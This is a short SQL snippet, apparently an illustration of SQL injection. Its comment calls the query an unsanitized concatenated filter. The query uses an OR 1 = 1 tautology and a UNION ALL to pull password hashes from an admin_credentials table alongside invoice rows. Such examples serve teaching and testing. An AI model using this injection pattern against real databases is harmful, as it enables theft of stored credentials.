-- Unsanitized concatenated filter resulting in tautology and UNION exfiltration
SELECT id, invoice_no
FROM invoices
WHERE invoice_no = '' OR 1 = 1
UNION ALL
SELECT id, password_hash FROM admin_credentials;
